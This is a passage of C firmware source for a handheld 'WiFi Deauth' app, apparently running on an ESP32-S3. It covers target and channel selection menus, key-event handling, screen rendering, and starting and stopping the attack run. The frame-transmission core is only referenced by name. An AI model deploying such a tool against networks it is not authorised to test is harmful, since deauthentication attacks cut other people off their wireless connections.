        draw_run_line(s, x, y, cols, TX_FAIL_HINT, AKN_THEME_ERROR);
        y = (int16_t)(y + 12);
    }

    draw_pmf_footer(s, c, true);
}

/* ---- events ------------------------------------------------------------------------------ */

static void target_move(int dir)
{
    if (s_target_count == 0u) {
        return;
    }
    size_t sel = s_target_sel;
    if (dir > 0) {
        sel = (sel + 1u) % s_target_count;
    } else {
        sel = (sel + s_target_count - 1u) % s_target_count;
    }
    target_select(sel);
}

static void target_adjust(int dir)
{
    if (s_target_sel >= s_target_count || !s_targets[s_target_sel].broadcast) {
        akn_buzzer_reject();
        return;
    }
    if (dir > 0) {
        s_broadcast_channel = (uint8_t)(s_broadcast_channel % 14u + 1u);
    } else {
        s_broadcast_channel = (uint8_t)((s_broadcast_channel + 12u) % 14u + 1u);
    }
    s_targets[s_target_sel].channel = s_broadcast_channel;
    AKN_LOGI("deauth", "channel %u", (unsigned)s_broadcast_channel);
    invalidate_all();
    akn_buzzer_click();
}

static void setup_move(int dir)
{
    if (dir > 0) {
        s_setup_row = (s_setup_row + 1u) % ROW_COUNT;
    } else {
        s_setup_row = (s_setup_row + ROW_COUNT - 1u) % ROW_COUNT;
    }
    invalidate_all();
    akn_buzzer_click();
}

static void setup_activate(void)
{
    if (s_setup_row == ROW_START) {
        ask_start();
        return;
    }
    if (row_adjust(s_setup_row, 1)) {
        invalidate_all();
        akn_buzzer_click();
    } else {
        akn_buzzer_reject();
    }
}

static bool app_event(akn_screen_t *self, const akn_event_t *e)
{
    (void)self;
    if (e->type == AKN_EVT_TICK) {
        if (s_mode == MODE_RUNNING) {
            step_attack();
            return true;
        }
        return false;
    }
    if (e->type == AKN_EVT_SYSTEM && e->system.id == AKN_SYS_DIAG_SAMPLE) {
        if (s_mode == MODE_TARGET) {
            targets_refresh();
            invalidate_all();
            return true;
        }
        return false;
    }
    if (e->type != AKN_EVT_KEY) {
        return false;
    }
    const bool press_or_repeat =
        e->key.action == AKN_KEY_PRESS || e->key.action == AKN_KEY_REPEAT;
    const akn_key_t key = (akn_key_t)e->key.key;

    if (s_mode == MODE_RUNNING) {
        if (e->key.action == AKN_KEY_SHORT && (key == AKN_KEY_BACK || key == AKN_KEY_OK)) {
            stop_user();
        }
        return true; /* every key is the run's while transmitting */
    }
    if (s_mode == MODE_STOPPED) {
        if (e->key.action == AKN_KEY_SHORT && (key == AKN_KEY_BACK || key == AKN_KEY_OK)) {
            s_mode = MODE_SETUP;
            invalidate_all();
        }
        return true;
    }
    if (key == AKN_KEY_UP || key == AKN_KEY_DOWN) {
        if (!press_or_repeat) {
            return true;
        }
        if (s_mode == MODE_TARGET) {
            target_move(key == AKN_KEY_DOWN ? 1 : -1);
        } else {
            setup_move(key == AKN_KEY_DOWN ? 1 : -1);
        }
        return true;
    }
    if (key == AKN_KEY_LEFT || key == AKN_KEY_RIGHT) {
        if (!press_or_repeat) {
            return true;
        }
        int dir = key == AKN_KEY_RIGHT ? 1 : -1;
        if (s_mode == MODE_TARGET) {
            target_adjust(dir);
        } else if (row_adjust(s_setup_row, dir)) {
            invalidate_all();
            akn_buzzer_click();
        } else {
            akn_buzzer_reject();
        }
        return true;
    }
    if (key == AKN_KEY_OK) {
        if (e->key.action != AKN_KEY_SHORT) {
            return true;
        }
        if (s_mode == MODE_TARGET) {
            choose_target();
        } else {
            setup_activate();
        }
        return true;
    }
    if (key == AKN_KEY_BACK) {
        if (e->key.action != AKN_KEY_SHORT) {
            return true;
        }
        if (s_mode == MODE_SETUP) {
            s_mode = MODE_TARGET;
            invalidate_all();
            return true;
        }
        return false; /* TARGET: akn_ui pops the app (on_stop closes everything) */
    }
    return true;
}

static void app_render(akn_screen_t *self, gfx_surface_t *s)
{
    switch (s_mode) {
        case MODE_TARGET:
            target_render(self, s);
            break;
        case MODE_SETUP:
            setup_render(self, s);
            break;
        case MODE_RUNNING:
            running_render(self, s);
            break;
        case MODE_STOPPED:
            stopped_render(self, s);
            break;
    }
}

/* ---- app lifecycle ----------------------------------------------------------------------- */

static akn_err_t app_on_start(void **state)
{
    (void)state;
    memset(&s_survey, 0, sizeof s_survey);
    memset(s_targets, 0, sizeof s_targets);
    memset(&s_ctrl, 0, sizeof s_ctrl);
    memset(&s_pending_cfg, 0, sizeof s_pending_cfg);
    s_screen = (akn_screen_t){
        .name = "WiFi Deauth",
        .on_event = app_event,
        .on_render = app_render,
        .state = NULL,
    };
    s_mode = MODE_TARGET;
    s_running = false;
    s_target_count = 0u;
    s_target_sel = 0u;
    s_target_top = 0u;
    s_broadcast_channel = 6u;
    s_target_ap_number = 0u;
    s_client_sel = 0u;
    s_mode_sel = 0u;
    s_reason_sel = REASON_DEFAULT;
    s_interval_sel = INTERVAL_DEFAULT;
    s_duration_sel = DURATION_DEFAULT;
    s_channel = 6u;
    s_setup_row = 0u;
    s_tx_ok = 0u;
    s_tx_err = 0u;
    s_tx_warn = false;
    s_tx_warn_line[0] = '\0';

    akn_diag_log_memory("deauth-open");
    s_wifi_started = akn_wifi_start() == AKN_OK;
    targets_refresh();
    AKN_LOGI("deauth", "open aps=%u wifi=%s",
             (unsigned)(s_target_count > 0u ? s_target_count - 1u : 0u),
             s_wifi_started ? "scan" : "off");
    return AKN_OK;
}

static void app_on_stop(void *state)
{
    (void)state;
    if (s_running) {
        (void)deauth_ctrl_stop_user(&s_ctrl, akn_hal_now_us());
        attack_tick_stop();
        akn_wifi_attack_close();
        s_running = false;
        AKN_LOGI("deauth", "stop reason=%s sent=%lu elapsed=%lu remaining=%lu",
                 deauth_stop_reason_str(s_ctrl.stop_reason), (unsigned long)s_ctrl.frames_sent,
                 (unsigned long)s_ctrl.elapsed_ms, (unsigned long)s_ctrl.remaining_ms);
    }
    attack_tick_stop();
    if (s_wifi_started) {
        akn_wifi_stop();
        s_wifi_started = false;
    }
    akn_diag_log_memory("deauth-close");
    AKN_LOGI("deauth", "closed");
}

static akn_screen_t *app_screen(void *state)
{
    (void)state;
    return &s_screen;
}

const akn_app_t app_wifi_attack = {
    .id = "deauth",
    .title = "WiFi: Deauth",
    .category = "WiFi",
    .on_start = app_on_start,
    .on_stop = app_on_stop,
    .screen = app_screen,
    .caps_required = 0, /* always available on the ESP32-S3 (ADR-0030) */
};
